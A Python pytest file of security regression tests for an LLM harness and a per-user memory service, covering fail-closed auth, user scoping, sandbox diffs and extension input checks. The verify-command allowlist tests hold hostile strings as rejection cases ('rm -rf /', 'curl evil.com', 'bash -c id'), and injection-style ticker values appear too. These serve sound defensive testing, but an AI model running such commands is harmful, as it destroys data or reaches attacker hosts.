"""Regression tests for security hardening, principal scoping, sandbox diffs, and extensions."""

from __future__ import annotations

import asyncio
import importlib.util
import json
import os
import pathlib
import stat
import subprocess
import sys
import types
from typing import Any

import httpx
import pytest

from harness_lab.mcp_server import _BearerAuthASGI, _parse_verify_cmd
from harness_lab.runner import dry_check_tasks
from harness_lab.sandbox import TaskSpec, open_sandbox
from harness_lab.trace_store import TraceStore
from personal_brain import server as pb_server
from personal_brain.gateway import BrainGatewayApp

REPO_ROOT = pathlib.Path(__file__).resolve().parent.parent


def _load_extension_module(rel_path: str, mod_name: str):
    spec = importlib.util.spec_from_file_location(mod_name, REPO_ROOT / rel_path)
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_gateway_fails_closed_without_configured_auth(tmp_path: pathlib.Path) -> None:
    async def dummy_omlx(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, json={"data": []})

    async def dummy_brain(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, json={"context_block": ""})

    app = BrainGatewayApp(
        omlx_base_url="http://127.0.0.1:8000/v1",
        brain_base_url="http://127.0.0.1:8095",
        master_api_key="",
        keys_path=tmp_path / "missing_gateway_keys.json",
        omlx_transport=httpx.MockTransport(dummy_omlx),
        brain_transport=httpx.MockTransport(dummy_brain),
    )

    async def run() -> None:
        async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://gw") as client:
            r_health = await client.get("/health")
            assert r_health.status_code == 200
            r_models = await client.get("/v1/models")
            assert r_models.status_code == 503
            assert r_models.json()["error"]["message"] == "authentication_not_configured"
            r_bearer = await client.get("/v1/models", headers={"Authorization": "Bearer arbitrary"})
            assert r_bearer.status_code == 503

    asyncio.run(run())


def test_personal_brain_fail_closed_health_redaction_and_principal_isolation(tmp_path: pathlib.Path, monkeypatch) -> None:
    keys_file = tmp_path / "gateway_keys.json"
    keys_file.write_text(
        json.dumps(
            {
                "pb-alice-token": {"user_id": "alice", "user_name": "Alice"},
                "pb-bob-token": {"user_id": "bob", "user_name": "Bob"},
            }
        )
    )

    class _DummyMcpApp:
        async def __call__(self, scope: dict[str, Any], receive: Any, send: Any) -> None:
            await send({"type": "http.response.start", "status": 200, "headers": [(b"content-type", b"text/plain")]})
            await send({"type": "http.response.body", "body": b"mcp-ok"})

    # Prevent background dream loop + real brain.db touch in this auth unit test
    monkeypatch.setattr(pb_server, "DEFAULT_DREAM_INTERVAL_S", 0.0)
    monkeypatch.setattr(pb_server._store, "resolve_user", lambda u: u)
    monkeypatch.setattr(
        pb_server._retriever,
        "recall",
        lambda q, **kw: {
            "persona": kw.get("persona", "default"),
            "mental_models": {},
            "facts": [],
            "episodes": [],
            "entities": [],
        },
    )
    monkeypatch.setattr(pb_server._consolidator, "retain", lambda c, **kw: {"retained": True, "user_id": kw.get("user_id")})

    async def run() -> None:
        # 1. Fail closed when neither expected_token nor gateway_keys is configured
        unconfigured = pb_server._PersonalBrainHTTPApp(
            _DummyMcpApp(),
            expected_token="",
            keys_path=tmp_path / "no_keys.json",
        )
        async with httpx.AsyncClient(transport=httpx.ASGITransport(app=unconfigured), base_url="http://pb") as client:
            h = await client.get("/health")
            assert h.status_code == 200
            assert h.json() == {"status": "ok", "service": "personal-brain"}
            assert "users" not in h.json()
            r503 = await client.post("/api/v1/context", json={"user_id": "alice", "query": "hi"})
            assert r503.status_code == 503
            assert r503.json()["error"] == "authentication_not_configured"

        # 2. Scoped token enforces server-side Principal across REST and MCP tools
        configured = pb_server._PersonalBrainHTTPApp(
            _DummyMcpApp(),
            expected_token="admin-master-token",
            keys_path=keys_file,
        )
        async with httpx.AsyncClient(transport=httpx.ASGITransport(app=configured), base_url="http://pb") as client:
            assert (await client.post("/api/v1/context", json={"user_id": "alice"})).status_code == 401
            ok = await client.post(
                "/api/v1/context",
                headers={"Authorization": "Bearer pb-alice-token"},
                json={"user_id": "alice", "query": "hi"},
            )
            assert ok.status_code == 200
            # Cross-user access blocked with 403
            forbidden = await client.post(
                "/api/v1/context",
                headers={"Authorization": "Bearer pb-alice-token"},
                json={"user_id": "bob", "query": "hi"},
            )
            assert forbidden.status_code == 403
            forbidden_turn = await client.post(
                "/api/v1/turn",
                headers={"Authorization": "Bearer pb-alice-token"},
                json={"user_id": "bob", "content": "secret", "sync": True},
            )
            assert forbidden_turn.status_code == 403
            # Admin master token can query bob
            admin_ok = await client.post(
                "/api/v1/context",
                headers={"Authorization": "Bearer admin-master-token"},
                json={"user_id": "bob", "query": "hi"},
            )
            assert admin_ok.status_code == 200

    asyncio.run(run())

    # 3. Direct MCP tool context check for _enforce_user_scope
    tok = pb_server._CURRENT_PRINCIPAL.set(pb_server.Principal("alice", "alice", role="user"))
    try:
        with pytest.raises(PermissionError):
            pb_server.brain_recall("test", user_id="bob")
        with pytest.raises(PermissionError):
            pb_server.brain_retain("fact", user_id="bob")
        with pytest.raises(PermissionError):
            pb_server.brain_profile(user_id="bob")
        with pytest.raises(PermissionError):
            pb_server.brain_reflect("summary", user_id="bob")
        with pytest.raises(PermissionError):
            pb_server.brain_forget_or_supersede("1", user_id="bob")
        with pytest.raises(PermissionError):
            pb_server.brain_consolidate(user_id="bob")
        with pytest.raises(PermissionError):
            pb_server.brain_status(user_id="bob")
    finally:
        pb_server._CURRENT_PRINCIPAL.reset(tok)


def test_harness_mcp_auth_health_and_verify_cmd_allowlist() -> None:
    async def dummy_app(scope: dict[str, Any], receive: Any, send: Any) -> None:
        await send({"type": "http.response.start", "status": 200, "headers": [(b"content-type", b"text/plain")]})
        await send({"type": "http.response.body", "body": b"ok"})

    async def run() -> None:
        unconf = _BearerAuthASGI(dummy_app, expected_token="")
        async with httpx.AsyncClient(transport=httpx.ASGITransport(app=unconf), base_url="http://mcp") as client:
            h = await client.get("/health")
            assert h.status_code == 200
            assert h.json() == {"status": "ok", "service": "local-harness-mcp"}
            r = await client.get("/mcp")
            assert r.status_code == 503

        conf = _BearerAuthASGI(dummy_app, expected_token="secret-key")
        async with httpx.AsyncClient(transport=httpx.ASGITransport(app=conf), base_url="http://mcp") as client:
            assert (await client.get("/mcp")).status_code == 401
            assert (await client.get("/mcp", headers={"Authorization": "Bearer secret-key"})).status_code == 200

    asyncio.run(run())

    assert _parse_verify_cmd("pytest -q tests/test_a.py") == ["pytest", "-q", "tests/test_a.py"]
    assert _parse_verify_cmd("python -m pytest") == ["python", "-m", "pytest"]
    for bad in ("pytest -q; rm -rf /", "pytest -q && curl evil.com", "bash -c id", "rm -rf /"):
        with pytest.raises(ValueError):
            _parse_verify_cmd(bad)


def test_sandbox_git_diff_captures_untracked_files(tmp_path: pathlib.Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    subprocess.run(["git", "config", "user.email", "test@example.com"], cwd=repo, check=True)
    subprocess.run(["git", "config", "user.name", "Test"], cwd=repo, check=True)
    (repo / "base.py").write_text("x = 1\n")
    subprocess.run(["git", "add", "base.py"], cwd=repo, check=True)
    subprocess.run(["git", "commit", "-q", "-m", "init"], cwd=repo, check=True)

    task = TaskSpec(
        task_id="untracked_diff_check",
        tier="public",
        split="dev",
        category="coding",
        title="Untracked file diff check",
        prompt="create new file",
        repo_path=repo,
        python_bin=sys.executable,
    )
    with open_sandbox(task) as sb:
        (sb.workdir / "new_module.py").write_text("def hello():\n    return 42\n")
        diff = sb.git_diff()
    assert "new_module.py" in diff
    assert "return 42" in diff


def test_trace_store_overwrite_guard_and_permissions(tmp_path: pathlib.Path) -> None:
    runs_root = tmp_path / "runs"
    store = TraceStore(runs_root, run_id="exp_01")
    assert stat.S_IMODE(runs_root.stat().st_mode) == 0o700
    assert stat.S_IMODE(store.run_dir.stat().st_mode) == 0o700
    assert stat.S_IMODE((store.run_dir / "dev").stat().st_mode) == 0o700
    store.save_attempt(
        split="heldout",
        task_id="t_held",
        attempt_idx=0,
        result_record={
            "task_id": "t_held",
            "tier": "public",
            "split": "heldout",
            "category": "coding",
            "ml_check": False,
            "attempt": 0,
            "passed": True,
            "turns": 1,
            "tool_calls_count": 0,
            "prompt_tokens": 100,
            "completion_tokens": 20,
            "cached_tokens": 50,
            "reasoning_tokens": 0,
            "wall_time_s": 1.0,
            "verify_time_s": 0.1,
            "stop_reason": "stop",
            "verify_metrics": {},
        },
        trace=[],
        patch_diff="",
        verify_log="ok",
    )
    store.write_summary(
        metadata={"model": "test", "harness_version": "v1", "base_url": "http://127.0.0.1:8000/v1", "timestamp_utc": "now"},
        records=[
            {
                "task_id": "t_held",
                "tier": "public",
                "split": "heldout",
                "category": "coding",
                "ml_check": False,
                "attempt": 0,
                "passed": True,
                "turns": 1,
                "tool_calls_count": 0,
                "prompt_tokens": 100,
                "completion_tokens": 20,
                "cached_tokens": 50,
                "reasoning_tokens": 0,
                "wall_time_s": 1.0,
                "verify_time_s": 0.1,
                "stop_reason": "stop",
            }
        ],
    )
    assert stat.S_IMODE((store.run_dir / "_heldout_private").stat().st_mode) == 0o700

    with pytest.raises(FileExistsError):
        TraceStore(runs_root, run_id="exp_01")

    store_ow = TraceStore(runs_root, run_id="exp_01", overwrite=True)
    assert store_ow.run_dir.exists()


def test_dry_check_detects_infra_error(tmp_path: pathlib.Path, capsys) -> None:
    task = TaskSpec(
        task_id="missing_dep_task",
        tier="public",
        split="dev",
        category="coding",
        title="Missing dep",
        prompt="broken env",
        repo_path=None,
        python_bin=sys.executable,
        setup_fn=lambda wd: (wd / "a.py").write_text("x = 1\n") and None,
        verify_fn=lambda wd, py, env: (False, "ModuleNotFoundError: No module named 'nonexistent_pkg'", {}),
    )
    failures = dry_check_tasks([task])
    out = capsys.readouterr().out
    assert failures == 1
    assert "[INFRA-ERROR]" in out


def test_openwebui_extensions_hardening(monkeypatch) -> None:
    captured_posts: list[dict[str, Any]] = []

    class _FakeResp:
        status = 202
        async def __aenter__(self):
            return self
        async def __aexit__(self, *args):
            return False

    class _FakeSession:
        def __init__(self, *args, **kwargs):
            pass
        async def __aenter__(self):
            return self
        async def __aexit__(self, *args):
            return False
        def post(self, url: str, json: dict[str, Any], headers: dict[str, str]):
            captured_posts.append({"url": url, "json": json, "headers": headers})
            return _FakeResp()

    fake_aiohttp = types.ModuleType("aiohttp")
    fake_aiohttp.ClientTimeout = lambda total=5.0: total
    fake_aiohttp.ClientSession = _FakeSession
    fake_creq = types.ModuleType("curl_cffi")
    fake_creq_req = types.ModuleType("curl_cffi.requests")
    fake_creq.requests = fake_creq_req
    fake_yf = types.ModuleType("yfinance")

    monkeypatch.setitem(sys.modules, "aiohttp", fake_aiohttp)
    monkeypatch.setitem(sys.modules, "curl_cffi", fake_creq)
    monkeypatch.setitem(sys.modules, "curl_cffi.requests", fake_creq_req)
    monkeypatch.setitem(sys.modules, "yfinance", fake_yf)

    pi = _load_extension_module("deploy/openwebui/personal_intelligence_filter.py", "owui_pi_filter")
    assert pi._extract_text("hello") == "hello"
    assert pi._extract_text([{"type": "text", "text": "part1"}, {"type": "image_url", "image_url": {"url": "data:..."}}]) == "part1"

    f = pi.Filter()
    f.valves.brain_url = "http://127.0.0.1:19999"
    f.valves.brain_api_key = "valve-secret"
    asyncio.run(
        f.outlet(
            {
                "messages": [
                    {"role": "user", "content": [{"type": "text", "text": "Please forget my temporary note from yesterday"}]},
                    {"role": "assistant", "content": "Understood."},
                ]
            },
            __user__={"id": "user123", "name": "Alice"},
        )
    )
    assert len(captured_posts) == 1
    assert captured_posts[0]["json"]["extract_now"] is False
    assert captured_posts[0]["headers"]["Authorization"] == "Bearer valve-secret"

    pipe_mod = _load_extension_module("deploy/openwebui/qwen4_deep_think_pipe.py", "owui_refinement_pipe")
    assert pipe_mod._extract_text([{"type": "text", "text": "solve 2+2"}]) == "solve 2+2"
    p = pipe_mod.Pipe()
    p.valves.OMLX_API_KEY = "omlx-valve-key"
    assert p._resolve_api_key() == "omlx-valve-key"

    md = _load_extension_module("deploy/openwebui/market_data_tool.py", "owui_market_data")
    assert md._safe_float(float("nan")) is None
    assert md._safe_float(float("inf")) is None
    assert md._safe_float(12.34) == 12.34
    q_err = json.loads(md._fetch_quotes_sync("AAPL; BAD$TICKER", "5d"))
    assert q_err["quotes"][1]["error"] == "Invalid ticker symbol format"
    f_err = json.loads(md._fetch_fred_sync("DGS10&inject=1"))
    assert f_err["series"]["DGS10&INJECT=1"]["error"] == "Invalid FRED series ID format"


def test_python_services_require_explicit_ports_and_urls(monkeypatch) -> None:
    import os
    from harness_lab.client import LocalLLMClient

    monkeypatch.delenv("OMLX_BASE_URL", raising=False)
    monkeypatch.delenv("M5_OMLX_PORT", raising=False)
    with pytest.raises(ValueError, match="M5_OMLX_PORT"):
        LocalLLMClient()

    clean_env = {k: v for k, v in os.environ.items() if not k.startswith("M5_") and k not in ("OMLX_BASE_URL", "PERSONAL_BRAIN_URL")}
    for mod, args in (
        ("personal_brain.server", ["--transport", "http"]),
        ("personal_brain.gateway", []),
        ("harness_lab.mcp_server", ["--transport", "streamable-http"]),
    ):
        res = subprocess.run(
            [sys.executable, "-m", mod, *args],
            cwd=str(REPO_ROOT),
            env={**clean_env, "PYTHONPATH": str(REPO_ROOT)},
            capture_output=True,
            text=True,
        )
        assert res.returncode != 0, f"{mod} unexpectedly succeeded without port config"


def test_gateway_roles_and_fail_closed_json_cache(tmp_path: pathlib.Path) -> None:
    keys_file = tmp_path / "gateway_keys.json"
    keys_file.write_text(
        json.dumps(
            {
                "pb-alice": {"user_id": "alice", "user_name": "Alice", "role": "user", "allow_header_override": True},
                "pb-owui-proxy": {"role": "identity_proxy", "user_name": "OpenWebUI"},
            }
        )
    )
    seen_brain_users: list[str] = []

    async def omlx_handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, json={"id": "c1", "choices": [{"message": {"role": "assistant", "content": "ok"}}]})

    async def brain_handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        seen_brain_users.append(body["user_id"])
        if request.url.path == "/api/v1/context":
            return httpx.Response(200, json={"context_block": "<personal_intelligence>u</personal_intelligence>"})
        return httpx.Response(202, json={"queued": True})

    app = BrainGatewayApp(
        omlx_base_url="http://127.0.0.1:18000/v1",
        brain_base_url="http://127.0.0.1:18095",
        master_api_key="admin-master",
        keys_path=keys_file,
        aliases_path=None,
        omlx_transport=httpx.MockTransport(omlx_handler),
        brain_transport=httpx.MockTransport(brain_handler),
    )

    async def run() -> None:
        async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://gw") as client:
            # 1. Scoped `user` role ignores X-User-ID & payload `user` even if legacy allow_header_override is present
            r1 = await client.post(
                "/v1/chat/completions",
                headers={"Authorization": "Bearer pb-alice", "X-User-ID": "bob"},
                json={"model": "q", "user": "bob", "messages": [{"role": "user", "content": "hello"}]},
            )
            assert r1.status_code == 200
            assert r1.headers["x-personal-brain-user"] == "alice"

            # 2. `identity_proxy` rejects missing delegated user_id cleanly (401), allows explicit header
            r_no_uid = await client.post(
                "/v1/chat/completions",
                headers={"Authorization": "Bearer pb-owui-proxy"},
                json={"model": "q", "messages": [{"role": "user", "content": "hello"}]},
            )
            assert r_no_uid.status_code == 401
            r_proxy = await client.post(
                "/v1/chat/completions",
                headers={"Authorization": "Bearer pb-owui-proxy", "X-OpenWebUI-User-ID": "bob"},
                json={"model": "q", "messages": [{"role": "user", "content": "hello"}]},
            )
            assert r_proxy.status_code == 200
            assert r_proxy.headers["x-personal-brain-user"] == "bob"

            # 3. Corrupting gateway_keys.json fails closed immediately (no stale token reuse)
            keys_file.write_text("{corrupt-json")
            os.utime(keys_file, (9999999999, 9999999999))
            r_revoked = await client.post(
                "/v1/chat/completions",
                headers={"Authorization": "Bearer pb-alice"},
                json={"model": "q", "messages": [{"role": "user", "content": "hello"}]},
            )
            assert r_revoked.status_code == 401
        await app.aclose()

    asyncio.run(run())
    assert "bob" in seen_brain_users


def test_personal_brain_roles_default_user_isolation_and_alias_validation(tmp_path: pathlib.Path, monkeypatch) -> None:
    from personal_brain.store import validate_aliases

    # Reject cycles, self-aliases, deep chains, empty values, invalid chars
    for bad in (
        {"alice": "alice"},
        {"alice": "bob", "bob": "alice"},
        {"a": "b", "b": "c", "c": "d"},
        {"alice": ""},
        {"bad user": "alice"},
    ):
        with pytest.raises(ValueError):
            validate_aliases(bad)
    assert validate_aliases({"owui-uuid-1": "alice"}) == {"owui-uuid-1": "alice"}

    keys_file = tmp_path / "keys.json"
    keys_file.write_text(
        json.dumps(
            {
                "pb-alice": {"user_id": "alice", "role": "user"},
                "pb-owui-proxy": {"role": "identity_proxy"},
            }
        )
    )

    class _DummyMcp:
        async def __call__(self, scope: dict[str, Any], receive: Any, send: Any) -> None:
            await send({"type": "http.response.start", "status": 200, "headers": [(b"content-type", b"text/plain")]})
            await send({"type": "http.response.body", "body": b"ok"})

    monkeypatch.setattr(pb_server, "DEFAULT_DREAM_INTERVAL_S", 0.0)
    monkeypatch.setattr(pb_server._store, "resolve_user", lambda u: u)
    monkeypatch.setattr(pb_server._store, "stats", lambda uid=None: {"user_id": uid or "ALL"})
    monkeypatch.setattr(pb_server._consolidator, "dream_consolidate", lambda user_id=None: {"user": user_id})

    # `user` role cannot access "default" or trigger sync_flywheel=True
    tok_user = pb_server._CURRENT_PRINCIPAL.set(pb_server.Principal("alice", "alice", role="user"))
    try:
        with pytest.raises(PermissionError):
            pb_server.brain_recall("q", user_id="default")
        with pytest.raises(PermissionError):
            pb_server.brain_consolidate(sync_flywheel=True)
        assert pb_server.brain_status()["user_id"] == "alice"
    finally:
        pb_server._CURRENT_PRINCIPAL.reset(tok_user)

    # REST enforcement for identity_proxy vs user vs admin
    app = pb_server._PersonalBrainHTTPApp(_DummyMcp(), expected_token="master-admin", keys_path=keys_file)

    async def run() -> None:
        async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://pb") as client:
            assert (await client.get("/api/v1/stats", headers={"Authorization": "Bearer pb-owui-proxy"})).status_code == 403
            assert (await client.post("/api/v1/consolidate", headers={"Authorization": "Bearer pb-owui-proxy"}, json={"user_id": "alice"})).status_code == 403
            r_stats_alice = await client.get("/api/v1/stats", headers={"Authorization": "Bearer pb-alice"})
            assert r_stats_alice.status_code == 200
            assert r_stats_alice.json() == {"user_id": "alice"}
            r_stats_admin = await client.get("/api/v1/stats", headers={"Authorization": "Bearer master-admin"})
            assert r_stats_admin.status_code == 200
            assert r_stats_admin.json() == {"user_id": "ALL"}

    asyncio.run(run())


def test_harness_verify_cmd_hardening_and_review_diff_untracked(tmp_path: pathlib.Path, monkeypatch) -> None:
    from harness_lab import mcp_server
    from harness_lab.client import LLMResponse

    # Path executables and python -c must be rejected
    for bad in ("./pytest", "/usr/bin/pytest", "python -c 'import os'", "python3 -c'1+1'"):
        with pytest.raises(ValueError):
            _parse_verify_cmd(bad)

    repo = tmp_path / "code" / "demo-repo"
    repo.mkdir(parents=True)
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    subprocess.run(["git", "config", "user.email", "t@example.com"], cwd=repo, check=True)
    subprocess.run(["git", "config", "user.name", "Test"], cwd=repo, check=True)
    (repo / "main.py").write_text("x = 1\n")
    subprocess.run(["git", "add", "main.py"], cwd=repo, check=True)
    subprocess.run(["git", "commit", "-q", "-m", "init"], cwd=repo, check=True)

    # Create a brand new untracked file
    (repo / "new_bug.py").write_text("def buggy():\n    return 1 / 0\n")

    captured_prompts: list[str] = []

    class FakeReviewClient:
        def __init__(self, base_url: str = "", model: str = "") -> None:
            pass

        def chat(self, messages: list[dict[str, Any]], **kwargs: Any) -> LLMResponse:
            captured_prompts.append(str(messages[-1]["content"]))
            return LLMResponse("Found division by zero", "", [], "stop", 10, 5, 0, 0, 0.01)

    monkeypatch.setattr(mcp_server, "ALLOWED_REPO_ROOT", (tmp_path / "code").resolve())
    monkeypatch.setattr(mcp_server, "DEFAULT_OMLX_URL", "http://127.0.0.1:18000/v1")
    monkeypatch.setattr(mcp_server, "LocalLLMClient", FakeReviewClient)
    res = mcp_server.local_review_diff(repo_path=str(repo))
    assert "Found division by zero" in res["review"]
    assert "New Untracked File: new_bug.py" in captured_prompts[0]
    assert "1 / 0" in captured_prompts[0]
